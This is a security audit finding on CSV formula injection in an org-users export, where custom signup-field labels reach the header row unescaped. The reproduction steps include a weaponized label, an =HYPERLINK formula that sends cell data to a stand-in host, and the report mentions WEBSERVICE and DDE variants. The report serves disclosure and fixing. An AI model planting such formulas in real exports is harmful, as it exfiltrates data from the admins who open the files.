# VULN-023 — CSV formula injection in the org-users export **header** (custom signup-field labels unescaped)

- **Severity:** Low — the export's data cells are guarded but the header cells (attacker-set field labels) are not, so a formula fires when a higher-privileged user opens the export.
- **CVSS 3.1:** 4.6 — `AV:N/AC:L/PR:H/UI:R/S:C/C:L/I:L/A:N`
- **Confidence:** 9/10 (asymmetry confirmed)
- **Raw finding:** F-64
- **Category:** CSV/formula injection (CWE-1236)
- **Location:** `apps/api/src/services/orgs/users.py:454-460` (header, **unguarded**) vs `:518-530` (data cells, guarded); helper `:48-58` (`_csv_safe`); label write path `apps/api/src/services/orgs/orgs.py:1719,1737` (`update_org_signup_fields_config`)
- **Status:** CONFIRMED, reachable in this deployment.

## Description

The org-users CSV export neutralizes formula injection in every **data** cell via `_csv_safe`, which prefixes a leading `= + - @ \t \r` with a quote:

```python
# apps/api/src/services/orgs/users.py:48-58  (_csv_safe)
if isinstance(value, str) and value and value[0] in ("=", "+", "-", "@", "\t", "\r"):
    return "'" + value
return value
```
```python
# :520-530  — data row: every cell wrapped, including custom values (:518)
writer.writerow([_csv_safe(...), _csv_safe(user.username or ""), _csv_safe(user.email or ""), ...] + custom_values)
```

But the **header** row writes the custom signup-field labels/keys straight in, with **no** `_csv_safe`:

```python
# apps/api/src/services/orgs/users.py:454-460
writer.writerow(
    ["Name","Username","Email","Groups","Role","Joined","Email Verified","Signup Method","Last Login"]
    + [f.label or f.key for f in custom_fields])     # <-- unescaped attacker-controlled labels
```

Those labels/keys are attacker-controlled: they are set through `PUT /orgs/{id}/config/signup-fields` → `update_org_signup_fields_config` (`orgs.py:1719`), gated by `rbac_check(..., "update", ...)` (`:1737`) — i.e. an org **admin or maintainer**. So a maintainer can define a signup field whose *label* is `=HYPERLINK("http://evil/?x="&A1,"click")` (or `=WEBSERVICE(...)`, or a DDE `+cmd|…`), and that formula lands unescaped in row 1 of the export CSV. The guard's own comment (`:507-508`) calls the custom values "exactly the untrusted input `_csv_safe` exists for" — yet the label cells derived from the same admin-config surface skip it.

## Why it's a vulnerability

CSV formula injection crosses a **privilege and machine boundary**: the person who *sets* the label (admin/maintainer) is not the person who is harmed. The export is typically opened by an org admin or a platform **superadmin** on their own workstation; a spreadsheet app that auto-executes the leading-`=` formula can exfiltrate cell data via `=HYPERLINK`/`=WEBSERVICE`, or trigger DDE/command execution on older Excel. A malicious or compromised maintainer thus stages code/data-exfil against staff who open the report — a scope change (S:C) beyond the maintainer's own authority.

## Reproduction steps

1. As an org admin/maintainer, add a custom signup field with a weaponized label:
   ```http
   PUT http://localhost:29562/api/v1/orgs/1/config/signup-fields
   Cookie: LH_access=<admin/maintainer JWT>
   Content-Type: application/json

   {"fields":[{"key":"dept","label":"=HYPERLINK(\"http://evil.example/?d=\"&A2,\"click\")","type":"text"}]}
   ```
2. As a superadmin (or another admin), export org users:
   ```http
   GET http://localhost:29562/api/v1/orgs/1/users/export
   Cookie: LH_access=<superadmin JWT>
   ```
3. Open the downloaded CSV in Excel/LibreOffice with formula evaluation on → the header-row formula executes (`=HYPERLINK` renders a live link / `=WEBSERVICE` fetches attacker URL), whereas the same payload placed in a *data* cell would be inert (quote-prefixed).

## Impact & CVSS 3.1

Client-side code/data exfiltration on the machine of whoever opens the export (cross-privilege, incl. superadmin). Requires the victim to open the file in a formula-evaluating app (UI:R) and the attacker to already hold admin/maintainer (PR:H). **CVSS 4.6 (`AV:N/AC:L/PR:H/UI:R/S:C/C:L/I:L/A:N`)** — high privilege to plant, user interaction to fire, scope change to the victim's environment.

## Prerequisites

- Plant: org admin/maintainer (to set signup-field labels). Fire: a user opens the CSV in a spreadsheet app with formula execution enabled. No special version/flag.

## Suggested fix

Wrap the header cells in `_csv_safe` exactly like the data cells (`[_csv_safe(f.label or f.key) for f in custom_fields]`), and/or constrain signup-field `key`/`label` to a safe charset at write time in `update_org_signup_fields_config`.
